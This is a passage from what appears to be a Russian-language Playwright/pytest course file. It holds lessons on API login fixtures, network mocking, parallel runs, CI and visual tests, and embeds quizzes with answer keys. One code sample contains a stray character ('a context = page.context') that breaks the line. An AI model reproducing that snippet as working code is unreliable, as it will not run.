                  caption: 'Авторизация через API, проверка через UI',
                  code: 'def test_user_dashboard(logged_in_page, api_client):\n    # logged_in_page уже авторизован — но не через UI, а через API\n    response = api_client.get("/api/orders")\n    orders = response.json()\n\n    logged_in_page.goto("/orders")\n    expect(logged_in_page.get_by_role("listitem")).to_have_count(len(orders))\n    expect(logged_in_page.get_by_text(orders[0]["id"])).to_be_visible()',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'conftest.py — фикстуры API и UI',
                  code: 'import pytest\nfrom playwright.sync_api import Page, Playwright\n\n@pytest.fixture(scope="session")\ndef api_client(playwright: Playwright):\n    api = playwright.request.new_context(base_url="https://staging.example.com")\n    yield api\n    api.dispose()\n\n@pytest.fixture\ndef logged_in_page(page: Page, api_client):\n    # логин через API — секунды, а не минуты\n    response = api_client.post("/api/auth/login", data={\n        "email": "test@example.com",\n        "password": "secret",\n    })\n    token = response.json()["token"]\n\n    # передаём токен в браузер\n    page.context.add_cookies([{\n        "name": "auth_token", "value": token,\n        "domain": "staging.example.com", "path": "/",\n    }])\n    page.goto("/dashboard")\n    return page',
                },
                {
                  type: 'note',
                  text: 'Логин через UI на каждом тесте — это 2–3 секунды × 100 тестов = 5 минут. Логин через API — 100 мс × 100 = 10 секунд. Плюс UI-логин проверяется отдельным тестом, а не 100 раз в фикстуре.',
                },
                {
                  type: 'p',
                  text: 'Смешанный тест должен проверять то, что нельзя проверить через API, — отображение. Подготовку (пользователь, заказ, токен) делайте через API, а UI используйте для проверки результата. Это уменьшает число шагов в браузере и убирает зависимость от вёрстки форм, которые к сценарию не относятся.',
                },
                {
                  type: 'code',
                  caption: 'Заказ через API — проверка в UI',
                  lang: 'python',
                  code: '@pytest.fixture\ndef order(api_client):\n    order = api_client.create_order({\'sku\': \'A-1\', \'qty\': 1})\n    yield order\n    api_client.cancel_order(order[\'id\'])\n\ndef test_order_visible(page, order):\n    page.goto(\'/orders\')\n    expect(page.get_by_test_id(f\'order-{order["id"]}\')).to_be_visible()\n    expect(page.get_by_text(order[\'number\'])).to_be_visible()',
                },
                {
                  type: 'p',
                  text: 'Авторизацию в браузере удобнее передавать через `storage_state`, чем через `add_cookies`: состояние включает и куки, и localStorage, и переживает перезапуск контекста. Если приложение хранит токен в localStorage, после API-логина его можно положить через `page.add_init_script` или `context.add_init_script`, но storage_state чище.',
                },
                {
                  type: 'list',
                  items: [
                    'не проверяйте API тем же API-клиентом, который готовил данные: проверка должна быть независимой',
                    'после действия в UI дождитесь состояния бэкенда небольшим retry-хелпером wait_until(lambda: api.get_order(id)[\'status\'] == \'paid\', timeout=10), а не sleep',
                    'данные делайте уникальными (uuid, timestamp) — иначе параллель и повторные прогоны конфликтуют',
                    'teardown через API дешевле, чем удаление через UI, и не зависит от вёрстки',
                    'один тест на реальный UI-логин оставьте: остальные пусть логинятся через API',
                  ],
                },
              ],
            },
            {
              id: 'qa-l25-s3',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Зачем в смешанных тестах логиниться через API, а не через UI?',
                options: [
                  { id: 'a', text: 'UI-логин не работает в Playwright' },
                  { id: 'b', text: 'API-логин быстрее: не надо кликать по форме на каждом тесте' },
                  { id: 'c', text: 'API-логин надёжнее показывает, что UI работает' },
                  { id: 'd', text: 'Так принято в индустрии' },
                ],
                correct: ['b'],
                explanation:
                  'Сам UI-логин проверяется одним отдельным тестом. Остальным тестам нужен только результат — авторизованное состояние. API-логин даёт его за 100 мс вместо 2–3 сек и избавляет от зависимости от вёрстки формы.',
              },
            },
            {
              id: 'qa-l25-s4',
              title: 'API-клиент как класс',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Когда API-тестов становится много, запросы начинают дублироваться: headers, base_url, обработка ошибок. Выносят в отдельный класс `ApiClient` — аналог Page Object, только для HTTP.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'api_client.py',
                  code: 'class ApiClient:\n    def __init__(self, playwright, base_url, token=None):\n        headers = {"Authorization": f"Bearer {token}"} if token else {}\n        self.api = playwright.request.new_context(\n            base_url=base_url,\n            extra_http_headers=headers,\n        )\n\n    def get_user(self, user_id: int):\n        r = self.api.get(f"/users/{user_id}")\n        r.raise_for_status()\n        return r.json()\n\n    def create_order(self, payload: dict):\n        r = self.api.post("/orders", data=payload)\n        assert r.status == 201, r.text\n        return r.json()\n\n    def dispose(self):\n        self.api.dispose()',
                },
                {
                  type: 'list',
                  items: [
                    'ApiClient — тонкая обёртка: base_url, headers, методы',
                    'raise_for_status() — упасть на 4xx/5xx, а не молча вернуть JSON ошибки',
                    'assert r.status == 201 — если API вернул не то, сразу видно',
                    'dispose() — не забыть закрыть контекст (в фикстуре через yield)',
                    'По аналогии с Page Object: тест не знает URL-ов и headers',
                  ],
                },
                {
                  type: 'note',
                  text: 'Не путайте: Page Object — для UI (клики, локаторы). API-клиент — для HTTP (методы, схемы). Часто оба живут в одном проекте: pages/ для UI, api/ для запросов. Это норма.',
                },
                {
                  type: 'p',
                  text: 'API-клиент решает ту же задачу, что Page Object, но для HTTP: прячет base_url, заголовки, авторизацию и разбор ошибок. Тест вызывает `client.create_user(...)` и не знает, что внутри POST на `/v2/users`. Когда API меняет версию или появляется обязательный заголовок, правится один класс.',
                },
                {
                  type: 'code',
                  caption: 'Клиент с типизацией и внятными ошибками',
                  lang: 'python',
                  code: 'from pydantic import BaseModel\n\nclass User(BaseModel):\n    id: int\n    email: str\n    is_active: bool\n\nclass ApiClient:\n    def __init__(self, request_context):\n        self._ctx = request_context\n\n    def get_user(self, user_id: int) -> User:\n        r = self._ctx.get(f\'/users/{user_id}\')\n        if not r.ok:\n            raise AssertionError(f\'GET /users/{user_id} -> {r.status}: {r.text()}\')\n        return User.model_validate(r.json())\n\n    def close(self):\n        self._ctx.dispose()',
                },
                {
                  type: 'table',
                  caption: 'Что класть в клиент, а что нет',
                  head: ['В клиенте', 'Не в клиенте'],
                  rows: [
                    ['base_url и заголовки', 'бизнес-ожидания теста'],
                    ['разбор ошибок и типов', 'данные конкретного сценария'],
                    ['повторные запросы при 429/503', 'assert на бизнес-правила'],
                    ['логирование запросов', 'управление браузером'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Не превращайте клиент в «божественный объект» на 50 методов: делите по доменам (`UsersApi`, `OrdersApi`, `AuthApi`) и передавайте общий контекст. Для отладки включите логирование: `page.on(\'request\')` не подходит для API-контекста, поэтому логируйте метод, URL, статус и время в своём методе-обёртке.',
                },
              ],
            },
            {
              id: 'qa-l25-s5',
              title: 'Проверь себя: методы API',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте метод APIRequestContext и его назначение',
                pairs: [
                  { left: 'api.get("/users/1")', right: 'GET-запрос' },
                  { left: 'api.post("/orders", data=...)', right: 'POST с телом запроса' },
                  { left: 'response.to_be_ok()', right: 'Проверить, что статус 2xx (с auto-waiting)' },
                  { left: 'api.dispose()', right: 'Закрыть контекст, освободить ресурсы' },
                ],
                explanation:
                  'get/post/put/delete — HTTP-методы. to_be_ok — expect, не assert (умеет ждать). dispose — освобождение. На собеседовании middle QA: «чем APIRequestContext отличается от requests?» — «интеграция с Playwright, единый контекст с UI, auto-waiting в expect».',
              },
            },
          ],
        },
        {
          id: 'qa-l26',
          title: 'Перехват и мокирование сети',
          minutes: 30,
          steps: [
            {
              id: 'qa-l26-s1',
              title: 'page.route: подмена ответов',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Playwright умеет перехватывать сетевые запросы браузера и подменять их. Это открывает три сценария: тестирование edge-кейсов (ошибка 500, таймаут), ускорение (заглушки вместо реальных запросов) и изоляция (тест не зависит от staging-бэкенда).',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Подмена ответа API',
                  code: 'def test_error_message_on_server_error(page):\n    # перехватываем запрос и возвращаем 500\n    page.route("**/api/orders", lambda route: route.fulfill(\n        status=500,\n        body=\'{"error": "Internal error"}\',\n        content_type="application/json",\n    ))\n\n    page.goto("/orders")\n    expect(page.get_by_text("Не удалось загрузить заказы")).to_be_visible()',
                },
                {
                  type: 'list',
                  items: [
                    'page.route(pattern, handler) — перехватить запрос, URL которого совпадает с pattern',
                    '** в pattern — wildcard: **/api/* поймает всё, что содержит /api/',
                    'route.fulfill() — вернуть свой ответ: статус, тело, заголовки',
                    'route.continue_() — пропустить запрос дальше (к реальному серверу)',
                    'route.abort() — оборвать запрос как «нет сети»',
                  ],
                },
                {
                  type: 'p',
                  text: 'Маршруты можно вешать на `page` (только эта вкладка) или на `context` (все страницы контекста, включая новые). Если зарегистрировано несколько подходящих маршрутов, срабатывает последний добавленный — порядок регистрации обратный. Для общих моков (CDN, аналитика, API) удобнее `context.route`, для точечных — `page.route`.',
                },
                {
                  type: 'code',
                  caption: 'Шаблоны, регулярки и снятие маршрута',
                  lang: 'python',
                  code: 'page.route(\'**/api/orders*\', handler)          # glob\na context = page.context\ncontext.route(re.compile(r\'/api/v\\d+/users/\\d+\'), handler)\npage.route(lambda url: \'analytics\' in url, handler)\npage.unroute(\'**/api/orders*\')\n\n# воспроизведение записей из HAR\ncontext.route_from_har(\'network.har\', not_found=\'abort\')',
                },
                {
                  type: 'table',
                  caption: 'Шаблоны URL',
                  head: ['Шаблон', 'Что поймает'],
                  rows: [
                    ['**/api/*', 'всё, где есть /api/ после любого префикса'],
                    ['**/api/orders', 'ровно /api/orders в конце'],
                    ['**/*.{png,jpg}', 'картинки по расширению'],
                    ['re.compile(...)', 'полный контроль через регулярку'],
                    ['lambda url: ...', 'предикат на URL'],
                  ],
                },
                {
                  type: 'p',
                  text: '`route.continue_()` передаёт запрос дальше без изменений, `route.fallback()` — следующему обработчику (полезно при нескольких слоях моков), `route.abort()` рвёт соединение. Не вызывайте `continue_` и `fulfill` на одном маршруте: запрос уже обработан, повторный вызов даст ошибку. Маршруты действуют до закрытия контекста: в фикстуре сбрасывайте их через `unroute`, иначе мок протечёт в следующий тест и даст загадочное поведение.',
                },
              ],
            },
            {
              id: 'qa-l26-s2',
              title: 'Сценарии для моков',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Что мокать — не «всё подряд», а edge-кейсы, которые сложно или опасно воспроизвести на реальном бэкенде.',
                },
                {
                  type: 'table',
                  caption: 'Сценарии, где моки незаменимы',
                  head: ['Сценарий', 'Зачем мок'],
                  rows: [
                    ['HTTP 500', 'Не хотите ронять staging ради проверки обработки ошибки'],
                    ['Таймаут', 'Проверить, что UI покажет «Повторите попытку» через 30 сек'],
                    ['Пустой ответ', 'Проверить empty state («у вас пока нет заказов»)'],
                    ['Медленный ответ', 'Проверить индикатор загрузки'],
                    ['Некорректный JSON', 'Проверить, что фронт не падает'],
                  ],
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Медленный ответ: проверяем индикатор',
                  code: 'import time\n\ndef test_loading_indicator(page):\n    def slow_handler(route):\n        time.sleep(2)\n        route.continue_()\n\n    page.route("**/api/orders", slow_handler)\n    page.goto("/orders")\n\n    expect(page.get_by_role("progressbar")).to_be_visible()\n    expect(page.get_by_text("Заказ №1")).to_be_visible(timeout=5000)',
                },
                {
                  type: 'note',
                  text: 'Не мокайте успешные сценарии без причины. Если API реально работает и отвечает быстро — пусть тест проверяет настоящую интеграцию. Моки — для edge-кейсов и ускорения, а не для «изоляции от всего».',
                },
                {
                  type: 'p',
                  text: '`route.fulfill()` умеет отдавать ответ из файла (`path=...`), из строки (`body=...`), из объекта (`json=...`) и с любыми заголовками. Для проверки загрузки добавьте задержку в обработчике, но помните: синхронный `time.sleep` блокирует поток — в async-тестах используйте `await asyncio.sleep`. Это единственный легальный случай «сна» в UI-тестах.',
                },
                {
                  type: 'code',
                  caption: 'Stateful-мок и обрыв соединения',
                  lang: 'python',
                  code: 'state = {\'calls\': 0}\n\ndef handler(route):\n    state[\'calls\'] += 1\n    if state[\'calls\'] == 1:\n        route.fulfill(status=200, json={\'items\': []})\n    else:\n        route.fulfill(status=200, json={\'items\': [{\'id\': 1}]})\n\npage.route(\'**/api/orders\', handler)\npage.route(\'**/cdn/analytics.js\', lambda r: r.abort(\'blockedbyclient\'))',
                },
                {
                  type: 'table',
                  caption: 'Коды abort',
                  head: ['Код', 'Имитирует'],
                  rows: [
                    ['failed', 'сетевую ошибку'],
                    ['aborted', 'отмену пользователем/браузером'],
                    ['timedout', 'таймаут соединения'],
                    ['accessdenied', 'запрет доступа'],
                    ['connectionrefused', 'сервер недоступен'],
                    ['blockedbyclient', 'блокировку расширением/политикой'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Не подменяйте успешные ответы «на всякий случай»: тогда тест перестаёт проверять интеграцию и начинает проверять мок. Мок уместен для edge-кейсов (500, таймаут, пустой список, битый JSON), для отключения внешних сервисов (аналитика, капча, платёжный виджет) и для ускорения тяжёлых ответов.',
                },
              ],
            },
            {
              id: 'qa-l26-s3',
              title: 'Проверка исходящих запросов',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Проверить, что запрос ушёл с правильными данными',
                  code: 'def test_click_sends_correct_payload(page):\n    captured = {}\n\n    def capture(route):\n        captured["body"] = route.request.post_data_json\n        route.continue_()\n\n    page.route("**/api/orders", capture)\n    page.goto("/checkout")\n    page.get_by_label("Промокод").fill("SAVE10")\n    page.get_by_role("button", name="Оформить").click()\n\n    expect(page.get_by_text("Заказ оформлен")).to_be_visible()\n    assert captured["body"]["promo_code"] == "SAVE10"',
                },
                {
                  type: 'list',
                  items: [
                    'route.request.method, .url, .post_data_json — что было отправлено',
                    'route.request.headers — заголовки',
                    'Так проверяют, что фронт отправляет правильные данные — без моков ответа',
                    'Это «шпион», а не «заглушка»: запрос идёт дальше, но мы его подсмотрели',
                  ],
                },
                {
                  type: 'p',
                  text: 'Проверка исходящего запроса — это «шпион», а не «заглушка»: маршрут пропускает запрос дальше, но запоминает метод, URL, тело и заголовки. Так ловят баги, где фронтенд отправляет не тот промокод, не тот ID или забывает заголовок идемпотентности, — при этом реальный бэкенд продолжает работать.',
                },
                {
                  type: 'code',
                  caption: 'Перехват тела и заголовков',
                  lang: 'python',
                  code: 'captured = []\n\ndef spy(route):\n    req = route.request\n    captured.append({\n        \'method\': req.method,\n        \'url\': req.url,\n        \'body\': req.post_data_json,\n        \'headers\': req.all_headers(),\n    })\n    route.continue_()\n\npage.route(\'**/api/checkout\', spy)\n# ... действия ...\nassert captured[0][\'body\'][\'promo_code\'] == \'SAVE10\'\nassert captured[0][\'headers\'][\'idempotency-key\']',
                },
                {
                  type: 'p',
                  text: 'Если запрос не нужно задерживать, удобнее `page.expect_request`: он ждёт подходящий запрос и возвращает его, не требуя ручного маршрута. Комбинируйте с `expect_response`, когда важно проверить и отправку, и ответ. Предикат должен быть узким: иначе поймаете первый же аналитический запрос.',
                },
                {
                  type: 'list',
                  items: [
                    'проверяйте метод и путь, а не только тело',
                    'query-параметры смотрите через urlparse или r.url',
                    'для JSON используйте post_data_json, для форм — post_data',
                    'all_headers() возвращает заголовки в нижнем регистре',
                    'не привязывайтесь к порядку запросов, если он не гарантирован приложением',
                    'после теста снимайте маршрут, иначе он протечёт в следующий тест',
                  ],
                },
              ],
            },
            {
              id: 'qa-l26-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'multiple',
                question: 'Какие сценарии стоит покрыть через page.route?',
                options: [
                  { id: 'a', text: 'Проверка, что при 500 показывается сообщение об ошибке' },
                  { id: 'b', text: 'Проверка, что успешный заказ создаётся (happy path)' },
                  { id: 'c', text: 'Проверка индикатора загрузки при медленном ответе' },
                  { id: 'd', text: 'Проверка, что фронт отправляет промокод в теле запроса' },
                ],
                correct: ['a', 'c', 'd'],
                explanation:
                  'Happy path должен идти к реальному API — так проверяется настоящая интеграция. Моки оправданы для edge-кейсов (500, таймаут, медленно) и для подсматривания запросов (промокод).',
              },
            },
            {
              id: 'qa-l26-s5',
              title: 'Проверь себя: методы route',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте метод route и его назначение',
                pairs: [
                  { left: 'route.fulfill(status=500)', right: 'Вернуть свой ответ с заданным статусом' },
                  { left: 'route.continue_()', right: 'Пропустить запрос к реальному серверу' },
                  { left: 'route.abort()', right: 'Оборвать запрос как «нет сети»' },
                  { left: 'route.request.post_data_json', right: 'Прочитать тело исходящего запроса' },
                ],
                explanation:
                  'fulfill — подменить ответ. continue_ — пропустить. abort — оборвать. request — прочитать исходящие данные. Четыре метода покрывают 100% работы с page.route.',
              },
            },
          ],
        },
        {
          id: 'qa-l27',
          title: 'Параллельный запуск и CI',
          minutes: 25,
          steps: [
            {
              id: 'qa-l27-s1',
              title: 'Параллель по умолчанию',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'pytest-playwright по умолчанию запускает тесты последовательно. Для проекта на 100 UI-тестов это 10+ минут. Плагин pytest-xdist включает параллельный запуск — тесты распределяются по воркерам.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Установка и запуск',
                  code: 'pip install pytest-xdist\n\n# 4 параллельных воркера\npytest -n 4\n\n# автоопределение числа ядер\npytest -n auto\n\n# 4 воркера + останов на первом падении\npytest -n 4 -x',
                },
                {
                  type: 'p',
                  text: 'Параллель — не магия. Чтобы она работала, тесты должны быть независимы: не полагаться на общий стейт (один логин, одна БД), не модифицировать общие данные. Каждая фикстура создаёт своё окружение.',
                },
                {
                  type: 'note',
                  text: 'Если тесты начинают падать только с -n auto, но зелёные последовательно — почти всегда это shared state. Два теста одновременно пишут в одну строку БД, или один удаляет пользователя, которого использует другой. Фикс: уникальные данные на тест (uuid, timestamp в email).',
                },
                {
                  type: 'p',
                  text: 'xdist запускает контроллер и N воркеров — отдельных процессов. Каждый воркер выполняет свой набор тестов и имеет собственную session-фикстуру: база в памяти, кэш, браузер не разделяются. Это и есть причина, по которой `scope=\'session\'` не экономит ресурсы между воркерами и почему общий файл/БД ломает параллель.',
                },
                {
                  type: 'code',
                  caption: 'Уникальные данные и знание воркера',
                  lang: 'python',
                  code: 'import uuid\n\n@pytest.fixture\ndef user(api_client, worker_id):\n    email = f\'qa-{worker_id}-{uuid.uuid4().hex[:8]}@example.com\'\n    return api_client.create_user(email)\n\n@pytest.fixture(scope=\'session\')\ndef db_name(worker_id):\n    return f\'test_{worker_id}\'',
                },
                {
                  type: 'table',
                  caption: 'Почему падает только с -n',
                  head: ['Симптом', 'Причина', 'Решение'],
                  rows: [
                    ['дубли email/логинов', 'общий аккаунт', 'uuid в данных'],
                    ['тест удалил чужие данные', 'общая БД/таблица', 'схема на воркера или транзакции'],
                    ['падает то один, то другой', 'общий файл/кэш', 'tmp_path вместо общего пути'],
                    ['тесты видят чужой заказ', 'общий пользователь', 'пользователь на тест'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Фикстура `worker_id` есть у xdist: в одном воркере она возвращает `master`, в остальных — `gw0`, `gw1`. Это удобно для выбора БД, порта или каталога. Не используйте её для ветвления логики теста: тест должен вести себя одинаково на любом воркере, различаться должны только ресурсы. Для отладки таких падений запускайте подозрительный тест отдельно с `-n 0` и в паре с соседом: воспроизводимость важнее одного зелёного прогона.',
                },
              ],
            },
            {
              id: 'qa-l27-s2',
              title: 'Стратегии распределения',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Как xdist делит тесты',
                  code: '# load — по одному тесту (баланс)\npytest -n 4 --dist=load\n\n# loadscope — целыми классами/модулями (изоляция контекста)\npytest -n 4 --dist=loadscope\n\n# loadfile — по файлам (быстрее старт, менее сбалансированно)\npytest -n 4 --dist=loadfile',
                },
                {
                  type: 'list',
                  items: [
                    'load — оптимально для независимых тестов, но может «разбросать» связанные',
                    'loadscope — все тесты одного класса идут в один воркер (удобно для фикстур уровня class)',
                    'loadfile — все тесты одного файла в одном воркере: минимум setup/teardown',
                    'Выбор зависит от того, что дороже: setup окружения или баланс нагрузки',
                  ],
                },
                {
                  type: 'p',
                  text: 'Стратегия распределения — компромисс между балансом и стоимостью setup. `load` даёт лучшее выравнивание, но может раскидать связанные тесты по разным воркерам. `loadscope` держит класс/модуль вместе, сохраняя дорогие module-фикстуры. `loadfile` — самый предсказуемый: файл целиком в одном воркере.',
                },
                {
                  type: 'code',
                  caption: 'Группировка вручную',
                  lang: 'python',
                  code: 'import pytest\n\n@pytest.mark.xdist_group(\'payments\')\nclass TestPayments:\n    def test_card(self): ...\n    def test_refund(self): ...\n\n# pytest -n 4 --dist=loadgroup\n# тесты одной группы всегда в одном воркере',
                },
                {
                  type: 'table',
                  caption: 'Стратегии xdist',
                  head: ['Стратегия', 'Поведение', 'Когда'],
                  rows: [
                    ['load', 'по одному тесту, динамическая балансировка', 'независимые быстрые тесты'],
                    ['loadscope', 'класс/модуль целиком', 'дорогие module-фикстуры'],
                    ['loadfile', 'файл целиком', 'предсказуемость и минимум setup'],
                    ['loadgroup', 'по маркеру xdist_group', 'явные группы с общим ресурсом'],
                    ['worksteal', 'воркеры забирают тесты у медленных', 'очень неравномерные тесты'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Не гонитесь за идеальным балансом: разница в 10–15% времени между воркерами нормальна. Если один воркер стабильно в два раза медленнее, ищите тест-«тяжеловес» через `--durations`, а не меняйте стратегию вслепую. `--maxprocesses` ограничивает число воркеров сверху, не меняя `-n auto`. Фактическое распределение видно в логе xdist: контроллер печатает, сколько тестов взял каждый воркер и сколько времени он работал.',
                },
              ],
            },
            {
              id: 'qa-l27-s3',
              title: 'CI: GitHub Actions для Playwright',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'yaml',
                  caption: '.github/workflows/e2e.yml',
                  code: 'name: e2e\non: [pull_request]\n\njobs:\n  test:\n    runs-on: ubuntu-latest\n    strategy:\n      fail-fast: false\n      matrix:\n        shard: [1, 2, 3, 4]\n    steps:\n      - uses: actions/checkout@v4\n      - uses: actions/setup-python@v5\n        with: { python-version: "3.12" }\n      - run: pip install -r requirements.txt\n      - run: playwright install --with-deps chromium\n      - run: pytest -n auto --shard=${{ matrix.shard }}/4\n      - uses: actions/upload-artifact@v4\n        if: always()\n        with:\n          name: test-results-${{ matrix.shard }}\n          path: test-results/',
                },
                {
                  type: 'list',
                  items: [
                    'matrix.shard — разбиение на N независимых джоб, каждая запускает свою «порцию» тестов',
                    '--shard=1/4 — «первая четверть тестов»; xdist внутри джобы добавляет параллель',
                    'if: always() на upload-artifact — артефакты сохранятся, даже если тесты упали',
                    'fail-fast: false — если один shard упал, остальные продолжают (полная картина)',
                    '4 shard × 4 воркера = 16 параллельных тестов',
                  ],
                },
                {
                  type: 'note',
                  text: 'Для маленьких проектов шардинг избыточен. Начните с -n auto на одном раннере, добавляйте sharding, когда один прогон перевалит за 10–15 минут. Оптимум — 10 минут на PR, не больше.',
                },
                {
                  type: 'p',
                  text: 'В CI дороги не тесты, а установка зависимостей и браузеров. Кэшируйте pip-пакеты и каталог `~/.cache/ms-playwright`: это экономит 1–3 минуты на каждый запуск. Браузеры кэшируются по версии Playwright, поэтому ключ кэша должен включать версию из lock-файла.',
                },
                {
                  type: 'code',
                  caption: 'Кэш и артефакты в GitHub Actions',
                  lang: 'yaml',
                  code: 'steps:\n  - uses: actions/checkout@v4\n  - uses: actions/setup-python@v5\n    with: {python-version: \'3.12\', cache: pip}\n  - uses: actions/cache@v4\n    with:\n      path: ~/.cache/ms-playwright\n      key: pw-${{ hashFiles(\'requirements.txt\') }}\n  - run: pip install -r requirements.txt\n  - run: playwright install --with-deps chromium\n  - run: pytest -n auto --junitxml=report.xml\n  - uses: actions/upload-artifact@v4\n    if: always()\n    with:\n      name: results\n      path: |\n        test-results/\n        report.xml',
                },
                {
                  type: 'p',
                  text: '`--junitxml` нужен, чтобы CI показывал упавшие тесты во вкладке Tests, а не только в логе. Артефакты (`trace.zip`, скриншоты, Allure-results) загружайте с `if: always()`: при падении они и нужны. Для сервисов (PostgreSQL, Redis) используйте `services:` — это быстрее и надёжнее, чем `docker compose up` в шаге.',
                },
                {
                  type: 'list',
                  items: [
                    'matrix.shard × -n auto: 4 шарда по 4 воркера = 16 параллельных тестов',
                    'fail-fast: false — полная картина падений за один прогон',
                    'timeout-minutes: 20 — защита от зависшего браузера',
                    'concurrency с cancel-in-progress — отменять устаревшие прогоны на PR',
                    'секреты и токены — только через secrets, никогда в коде тестов',
                    'цель — 10–15 минут на PR; дольше — повод для шардинга или переноса проверок на API',
                  ],
                },
              ],
            },
            {
              id: 'qa-l27-s4',
              title: 'Проверь себя',
              type: 'quiz',
              quiz: {
                kind: 'single',
                question: 'Тесты зелёные последовательно, но падают с `pytest -n auto`. Что вероятнее всего?',
                options: [
                  { id: 'a', text: 'Playwright не поддерживает параллель' },
                  { id: 'b', text: 'Shared state: тесты мешают друг другу через общие данные' },
                  { id: 'c', text: 'Не хватает памяти' },
                  { id: 'd', text: 'Слишком много воркеров' },
                ],
                correct: ['b'],
                explanation:
                  'Параллель ломает тесты почти всегда из-за shared state: два теста пишут в одну строку БД, один удаляет пользователя другого, общий лог-файл. Фикс — уникальные данные на тест (uuid в email, timestamp в заказе).',
              },
            },
            {
              id: 'qa-l27-s5',
              title: 'Проверь себя: команды параллели',
              type: 'quiz',
              quiz: {
                kind: 'matching',
                question: 'Сопоставьте флаг и его назначение',
                pairs: [
                  { left: '-n auto', right: 'По числу ядер CPU' },
                  { left: '--dist=loadscope', right: 'Тесты одного класса — в один воркер' },
                  { left: '--shard=1/4', right: 'Первая четверть тестов (для GitHub Actions matrix)' },
                  { left: 'fail-fast: false', right: 'Не останавливать другие shard при падении одного' },
                ],
                explanation:
                  '-n auto — ядра. loadscope — по классам. shard — по четвертям. fail-fast: false — не обрывать остальные. Вместе дают «16 параллельных тестов вместо 1 последовательного».',
              },
            },
          ],
        },
        {
          id: 'qa-l28',
          title: 'Визуальное тестирование',
          minutes: 25,
          steps: [
            {
              id: 'qa-l28-s1',
              title: 'Скриншотные тесты',
              type: 'theory',
              blocks: [
                {
                  type: 'p',
                  text: 'Визуальное тестирование — это сравнение скриншота страницы с эталоном. Если пиксели разошлись — тест падает. Ловит регрессии вёрстки, которые не ловятся по DOM: сдвинулась кнопка на 5 px, поменялся цвет, уехал шрифт.',
                },
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Простейший визуальный тест',
                  code: 'def test_homepage_visual(page):\n    page.goto("/")\n    expect(page).to_have_screenshot()',
                },
                {
                  type: 'p',
                  text: 'При первом запуске Playwright создаст эталон (baseline). При следующих — сравнит. Если есть разница, создаст три файла: actual, expected, diff — их можно посмотреть глазами.',
                },
                {
                  type: 'code',
                  lang: 'bash',
                  caption: 'Управление эталонами',
                  code: 'pytest --update-snapshots      # обновить все эталоны\npytest --update-snapshots=changed  # только изменившиеся\n\n# эталоны лежат в tests/__snapshots__/ или рядом с тестом',
                },
                {
                  type: 'note',
                  text: 'Главная боль визуальных тестов — шум: шрифты, антиалиасинг, тултипы, случайные данные. Не снимайте скриншот всей страницы, если можно снять конкретный компонент. И настройте маску для динамических элементов.',
                },
                {
                  type: 'p',
                  text: 'Сравнение идёт попиксельно с порогом: Playwright использует pixelmatch и допускает небольшие различия антиалиасинга. Эталон хранится рядом с тестом в `__snapshots__` и коммитится в репозиторий — это часть кода, а не временный артефакт. При падении рядом появляются `actual`, `expected` и `diff`, по которым видно, что именно сдвинулось.',
                },
                {
                  type: 'code',
                  caption: 'Запуск визуальных тестов и артефакты',
                  lang: 'bash',
                  code: 'pytest --browser chromium            # эталоны привязаны к движку\npytest --browser chromium --headed   # визуальная отладка\npytest --ignore-snapshots            # пропустить визуальные проверки\npytest --output=test-results         # куда складывать actual, expected и diff',
                },
                {
                  type: 'table',
                  caption: 'Файлы при расхождении',
                  head: ['Файл', 'Что содержит', 'Действие'],
                  rows: [
                    ['expected', 'эталон из репозитория', 'сравнить с actual глазами'],
                    ['actual', 'текущий скриншот', 'понять, баг это или изменение'],
                    ['diff', 'подсвеченные различия', 'быстро найти сдвиг/цвет'],
                    ['trace.zip', 'контекст падения', 'проверить DOM и шаги'],
                  ],
                },
                {
                  type: 'p',
                  text: 'Главный враг визуальных тестов — разное окружение. Шрифты, сглаживание и размеры зависят от ОС, поэтому эталоны, снятые на macOS, падают на Linux-раннере. Решение: гонять визуальные тесты в официальном Docker-образе `mcr.microsoft.com/playwright` с зафиксированной версией и снимать эталоны в нём же. Если скриншотов много, храните их через Git LFS: бинарные файлы в обычном Git быстро раздувают историю и замедляют клонирование репозитория.',
                },
              ],
            },
            {
              id: 'qa-l28-s2',
              title: 'Практические приёмы',
              type: 'theory',
              blocks: [
                {
                  type: 'code',
                  lang: 'python',
                  caption: 'Скриншот с маской и допуском',
                  code: 'def test_product_card_visual(page):\n    page.goto("/products/1")\n\n    expect(page.get_by_test_id("product-card")).to_have_screenshot(\n        mask=[page.get_by_test_id("price"), page.get_by_test_id("rating")],\n        max_diff_pixels=100,\n    )',
                },
                {
                  type: 'list',
                  items: [
                    'mask=[...] — закрасить динамические элементы чёрным прямоугольником',
                    'max_diff_pixels — допуск по числу различающихся пикселей (для антиалиасинга)',
                    'max_diff_pixel_ratio — доля различающихся пикселей (0.01 = 1%)',
                    'animations="disabled" — отключить анимации на время скриншота',
                    'caret="hide" — скрыть курсор в input',
                  ],
                },
                {
                  type: 'p',
                  text: 'Что делать с масками: цены, даты, имена пользователей, счётчики, рейтинги — всё, что меняется между запусками. Если маска закрывает полстраницы — скриншот бесполезен: вы тестируете только пустые прямоугольники.',
                },
                {
                  type: 'p',
